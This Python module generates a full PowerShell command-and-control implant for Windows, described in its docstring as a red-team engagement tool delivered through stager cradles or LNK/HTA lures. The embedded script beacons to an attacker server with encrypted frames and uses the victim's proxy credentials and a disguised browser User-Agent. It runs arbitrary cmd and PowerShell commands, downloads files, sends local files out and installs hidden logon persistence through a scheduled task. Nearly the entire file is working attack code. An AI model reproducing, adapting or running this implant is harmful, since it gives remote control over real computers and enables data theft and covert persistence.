"""Native Windows PowerShell implant generator.

The Python beacon needs a Python runtime on the target — real Windows
endpoints do not have one. This generates a self-contained PowerShell 5.1
script (no external modules, .NET Framework crypto only) that speaks the
same C2 protocol via the v2 AES-CBC+HMAC frames (see protocol.py), tunnels
through the *system proxy with the user's own credentials* (the single most
common real-network egress case), and presents a browser User-Agent.

Delivery: host the generated beacon.ps1 on the engagement VPS and point a
cradle at it (`segf lures stager <url>`), or embed via -EncodedCommand in an
LNK/HTA. Tasks: any cmd.exe line, plus sysinfo / sleep N / jitter N /
download <url> <path> / upload <path> / ps <b64-utf16le> / persist on|off.
"""
from __future__ import annotations

from pathlib import Path

from ..util import ua as _random_ua
from .protocol import psk_from

# NOTE: plain string with __TOKEN__ placeholders (PowerShell braces make
# str.format unusable here). Keep this ASCII-only for PS 5.1 encoded reads.
PS_TEMPLATE = r"""
param(
    [string]$Url = '__URL__',
    [string]$PskHex = '__PSK_HEX__',
    [double]$Interval = __INTERVAL__,
    [double]$Jitter = __JITTER__,
    [string]$UserAgent = '__UA__',
    [long]$KillDate = __KILLDATE__,
    [string]$StatePath = '__STATE__',
    [switch]$Once,
    [switch]$Insecure
)

$ErrorActionPreference = 'Continue'
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}
if ($Insecure) {
    [Net.ServicePointManager]::ServerCertificateValidationCallback = { param($s,$c,$ch,$e) return $true }
}

$script:SessionId = 0
$script:Seq = 0
$script:Key = $null
$script:Outbox = @()
$script:Stop = $false
$script:LocalInterval = $false
$script:Psk = $null

function To-B64Url([byte[]]$Bytes) {
    return ([Convert]::ToBase64String($Bytes) -replace '\+', '-' -replace '/', '_' -replace '=', '')
}
function From-B64Url([string]$Text) {
    $t = $Text.Replace('-', '+').Replace('_', '/')
    while ($t.Length % 4) { $t += '=' }
    return [Convert]::FromBase64String($t)
}
function Concat-Bytes([byte[]]$A, [byte[]]$B) {
    $m = New-Object IO.MemoryStream
    $m.Write($A, 0, $A.Length); $m.Write($B, 0, $B.Length)
    $r = $m.ToArray(); $m.Dispose(); return $r
}
function Utf8([string]$Text) { return [Text.Encoding]::UTF8.GetBytes($Text) }
function From-Utf8([byte[]]$Bytes) { return [Text.Encoding]::UTF8.GetString($Bytes) }

function Get-V2Keys([byte[]]$Key) {
    $sha = [Security.Cryptography.SHA256]::Create()
    $enc = $sha.ComputeHash((Concat-Bytes $Key (Utf8 '|segf-v2-enc')))
    $mac = $sha.ComputeHash((Concat-Bytes $Key (Utf8 '|segf-v2-mac')))
    return @{ enc = $enc; mac = $mac }
}
function V2-Encrypt([byte[]]$Key, [byte[]]$Plain, [byte[]]$Aad) {
    $keys = Get-V2Keys $Key
    $rng = New-Object Security.Cryptography.RNGCryptoServiceProvider
    $iv = New-Object byte[] 16; $rng.GetBytes($iv); $rng.Dispose()
    $aes = New-Object Security.Cryptography.AesManaged
    $aes.KeySize = 256; $aes.Mode = 'CBC'; $aes.Padding = 'PKCS7'
    $aes.Key = $keys.enc; $aes.IV = $iv
    $ct = $aes.CreateEncryptor().TransformFinalBlock($Plain, 0, $Plain.Length)
    $hmac = New-Object Security.Cryptography.HMACSHA256
    $hmac.Key = $keys.mac
    $tag = $hmac.ComputeHash((Concat-Bytes $Aad (Concat-Bytes $iv $ct)))
    return (Concat-Bytes ([byte[]]@(2)) (Concat-Bytes $iv (Concat-Bytes $ct $tag)))
}
function V2-Decrypt([byte[]]$Key, [byte[]]$Blob, [byte[]]$Aad) {
    if ($Blob.Length -lt 65 -or $Blob[0] -ne 2) { throw 'not a v2 frame' }
    $iv = $Blob[1..16]; $ct = $Blob[17..($Blob.Length - 33)]; $tag = $Blob[($Blob.Length - 32)..($Blob.Length - 1)]
    $keys = Get-V2Keys $Key
    $hmac = New-Object Security.Cryptography.HMACSHA256
    $hmac.Key = $keys.mac
    $expect = $hmac.ComputeHash((Concat-Bytes $Aad (Concat-Bytes ([byte[]]$iv) ([byte[]]$ct))))
    $ok = $true
    if ($expect.Length -ne $tag.Length) { $ok = $false }
    else { for ($i = 0; $i -lt $expect.Length; $i++) { if ($expect[$i] -ne $tag[$i]) { $ok = $false } } }
    if (-not $ok) { throw 'v2 MAC verification failed' }
    $aes = New-Object Security.Cryptography.AesManaged
    $aes.KeySize = 256; $aes.Mode = 'CBC'; $aes.Padding = 'PKCS7'
    $aes.Key = $keys.enc; $aes.IV = [byte[]]$iv
    return $aes.CreateDecryptor().TransformFinalBlock([byte[]]$ct, 0, $ct.Length)
}

function New-WebClient {
    $wc = New-Object Net.WebClient
    $wc.Encoding = [Text.Encoding]::UTF8
    $wc.Headers['User-Agent'] = $UserAgent
    try {
        $wc.Proxy = [Net.WebRequest]::GetSystemWebProxy()
        if ($wc.Proxy) { $wc.Proxy.Credentials = [Net.CredentialCache]::DefaultCredentials }
    } catch {}
    return $wc
}
function Post-Json([string]$Path, [string]$Json) {
    $wc = New-WebClient
    $wc.Headers['Content-Type'] = 'application/json'
    try { return $wc.UploadString($Url + $Path, $Json) } finally { $wc.Dispose() }
}
function Http-StatusCode($Exc) {
    try { return [int]$Exc.Exception.Response.StatusCode } catch { return 0 }
}

function Save-State {
    if (-not $StatePath) { return }
    try {
        $st = @{ sid = $script:SessionId; key = (To-B64Url $script:Key); seq = $script:Seq; outbox = @($script:Outbox) }
        ($st | ConvertTo-Json -Depth 5 -Compress) | Set-Content -Path $StatePath -Encoding UTF8
    } catch {}
}
function Load-State {
    if (-not $StatePath) { return $false }
    if (-not (Test-Path $StatePath)) { return $false }
    try {
        $st = Get-Content $StatePath -Raw | ConvertFrom-Json
        if ([int]$st.sid -le 0) { return $false }
        $script:SessionId = [int]$st.sid
        $script:Key = From-B64Url ([string]$st.key)
        $script:Seq = [int]$st.seq
        if ($st.outbox) { $script:Outbox = @($st.outbox) }
        return $true
    } catch { return $false }
}
function Clear-State {
    $script:SessionId = 0; $script:Seq = 0; $script:Outbox = @()
    $rng = New-Object Security.Cryptography.RNGCryptoServiceProvider
    $script:Key = New-Object byte[] 32; $rng.GetBytes($script:Key); $rng.Dispose()
    if ($StatePath) { Remove-Item $StatePath -ErrorAction SilentlyContinue }
}

function Register-Beacon {
    if (Load-State) { return }
    $payload = @{
        host = $env:COMPUTERNAME; user = $env:USERNAME
        hostname = [Net.Dns]::GetHostName()
        key = (To-B64Url $script:Key)
        nonce = ([Guid]::NewGuid().ToString('N').Substring(0, 16))
        ts = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
    }
    $blob = V2-Encrypt $script:Psk (Utf8 ($payload | ConvertTo-Json -Compress)) (Utf8 'segf|register')
    $body = @{ r = (To-B64Url $blob) } | ConvertTo-Json -Compress
    $lastErr = $null
    for ($attempt = 0; $attempt -lt 4; $attempt++) {
        try {
            $res = (Post-Json '/api/v1/register' $body) | ConvertFrom-Json
            $script:SessionId = [int]$res.sid
            if ($res.interval) { $script:Interval = [double]$res.interval }
            Save-State
            return
        } catch {
            $lastErr = $_
            Start-Sleep -Seconds (5 * ($attempt + 1))
        }
    }
    throw "registration failed: $lastErr"
}

function Kill-Reached {
    if ($KillDate -gt 0 -and [DateTimeOffset]::UtcNow.ToUnixTimeSeconds() -gt $KillDate) { return $true }
    return $false
}

function Truncate-Out([string]$Text) {
    if ($Text.Length -gt 12000) { return $Text.Substring(0, 12000) }
    return $Text
}

function Execute-Task([string]$Cmd) {
    $c = $Cmd.Trim()
    if ($c -match '^sysinfo$') {
        $os = ''
        try { $os = (Get-CimInstance Win32_OperatingSystem).Caption } catch {}
        return (@{ host = $env:COMPUTERNAME; user = $env:USERNAME; os = $os
                    cwd = (Get-Location).Path; pid = $PID } | ConvertTo-Json -Compress)
    }
    if ($c -match '^sleep\s+([0-9.]+)') {
        $script:Interval = [double]$Matches[1]; $script:LocalInterval = $true
        return "interval set to $($script:Interval)"
    }
    if ($c -match '^jitter\s+([0-9.]+)') {
        $script:Jitter = [Math]::Max(0.0, [Math]::Min(0.9, [double]$Matches[1]))
        return "jitter set to $($script:Jitter)"
    }
    if ($c -match '^exit$') { $script:Stop = $true; return '[exit requested]' }
    if ($c -match '^download\s+(\S+)\s+(.+)$') {
        $wc = New-WebClient
        try { $wc.DownloadFile($Matches[1], $Matches[2].Trim()); return "downloaded $($Matches[1]) -> $($Matches[2].Trim())" }
        catch { return "[download error: $_]" } finally { $wc.Dispose() }
    }
    if ($c -match '^upload\s+(.+)$') {
        $p = $Matches[1].Trim()
        try {
            $bytes = [IO.File]::ReadAllBytes($p)
            if ($bytes.Length -gt 15000) { $bytes = $bytes[0..14999] }
            return [Convert]::ToBase64String($bytes)
        } catch { return "[upload error: $_]" }
    }
    if ($c -match '^persist\s+(on|off)$') {
        $action = $Matches[1]
        if ($action -eq 'off') {
            schtasks.exe /Delete /TN 'SessionSync' /F 2>&1 | Out-Null
            return 'persistence removed'
        }
        if (-not $PSCommandPath) { return '[persist needs the beacon running from a .ps1 file]' }
        $dir = Join-Path $env:APPDATA 'Microsoft'
        $dest = Join-Path $dir 'session_sync.ps1'
        Copy-Item $PSCommandPath $dest -Force
        $tr = "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$dest`""
        schtasks.exe /Create /TN 'SessionSync' /TR $tr /SC ONLOGON /RL LIMITED /F 2>&1 | Out-Null
        return "persistence installed ($dest)"
    }
    if ($c -match '^ps\s+([A-Za-z0-9+/=]+)$') {
        try {
            $code = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($Matches[1]))
            $out = Invoke-Expression $code 2>&1 | Out-String
            if ($out.Trim()) { return (Truncate-Out $out.Trim()) }
            return '[no output]'
        } catch { return "[ps error: $_]" }
    }
    try {
        $out = (cmd.exe /c $c 2>&1 | Out-String).Trim()
        if ($out) { return (Truncate-Out $out) }
        return '[no output]'
    } catch { return "[execution error: $_]" }
}

function Beacon-Once([bool]$Retried = $false) {
    if (Kill-Reached) { throw 'kill date reached' }
    $pending = @($script:Outbox)
    $aad = Utf8 "segf|$($script:SessionId)|$($script:Seq)"
    $sealed = To-B64Url (V2-Encrypt $script:Key (Utf8 (@{ outputs = $pending } | ConvertTo-Json -Depth 5 -Compress)) $aad)
    $body = @{ s = $script:SessionId; q = $script:Seq; o = $sealed } | ConvertTo-Json -Compress
    try {
        $raw = Post-Json '/api/v1/beacon' $body
    } catch {
        if ((Http-StatusCode $_) -eq 404 -and -not $Retried) {
            Clear-State; Register-Beacon; return (Beacon-Once $true)
        }
        throw
    }
    $resp = $raw | ConvertFrom-Json
    $plain = V2-Decrypt $script:Key (From-B64Url ([string]$resp.d)) $aad
    $payload = From-Utf8 $plain | ConvertFrom-Json
    # Server proved receipt of this seq: drop exactly the acknowledged outputs.
    if ($pending.Count -gt 0 -and $script:Outbox.Count -ge $pending.Count) {
        if ($script:Outbox.Count -eq $pending.Count) { $script:Outbox = @() }
        else { $script:Outbox = @($script:Outbox[$pending.Count..($script:Outbox.Count - 1)]) }
    }
    $script:Seq += 1
    if (-not $script:LocalInterval -and $payload.interval) { $script:Interval = [double]$payload.interval }
    Save-State
    foreach ($task in @($payload.tasks)) {
        if ($null -eq $task) { continue }
        if (Kill-Reached) { Save-State; throw 'kill date reached' }
        $out = Execute-Task ([string]$task.cmd)
        $script:Outbox += @{ task_id = $task.id; output = $out }
        if ($script:Stop) { break }
    }
    Save-State
    return $payload
}

# ------------------------------------------------------------------------ main
$script:Psk = New-Object byte[] ($PskHex.Length / 2)
for ($i = 0; $i -lt $script:Psk.Length; $i++) {
    $script:Psk[$i] = [Convert]::ToByte($PskHex.Substring($i * 2, 2), 16)
}
$rng = New-Object Security.Cryptography.RNGCryptoServiceProvider
$script:Key = New-Object byte[] 32; $rng.GetBytes($script:Key); $rng.Dispose()

Register-Beacon
if ($Once) {
    $payload = Beacon-Once
    Write-Output "SID=$($script:SessionId)"
    Write-Output ($payload | ConvertTo-Json -Depth 5 -Compress)
    exit 0
}
while (-not $script:Stop) {
    if (Kill-Reached) { break }
    try { Beacon-Once } catch {}
    if ($script:Stop) { break }
    $factor = 1.0 + ((Get-Random -Minimum (-100) -Maximum 100) / 100.0) * $Jitter
    $delay = [Math]::Max(1.0, $script:Interval * $factor)
    Start-Sleep -Seconds ([int]$delay)
}
""".strip() + "\n"


def _ps_quote(value: str) -> str:
    """Value inside a PowerShell single-quoted string."""
    return str(value).replace("'", "''")


def ps_beacon_script(url: str, psk, *, interval: float = 60.0, jitter: float = 0.35,
                     user_agent: str | None = None, kill_hours: float = 0,
                     state_path: str = "") -> str:
    import time

    if isinstance(psk, bytes) and len(psk) == 32:
        psk_hex = psk.hex()
    elif isinstance(psk, bytes):
        psk_hex = psk_from(psk.decode("utf-8", errors="replace")).hex()
    else:
        psk_hex = psk_from(str(psk)).hex()
    kill_ts = int(time.time() + kill_hours * 3600) if kill_hours else 0
    return (PS_TEMPLATE
            .replace("__URL__", _ps_quote(url.rstrip("/")))
            .replace("__PSK_HEX__", psk_hex)
            .replace("__INTERVAL__", repr(float(interval)))
            .replace("__JITTER__", repr(float(jitter)))
            .replace("__UA__", _ps_quote(user_agent or _random_ua()))
            .replace("__KILLDATE__", str(kill_ts))
            .replace("__STATE__", _ps_quote(state_path)))


def write_ps_beacon(out: str | Path, url: str, psk, **kw) -> Path:
    p = Path(out)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(ps_beacon_script(url, psk, **kw), encoding="utf-8")
    return p
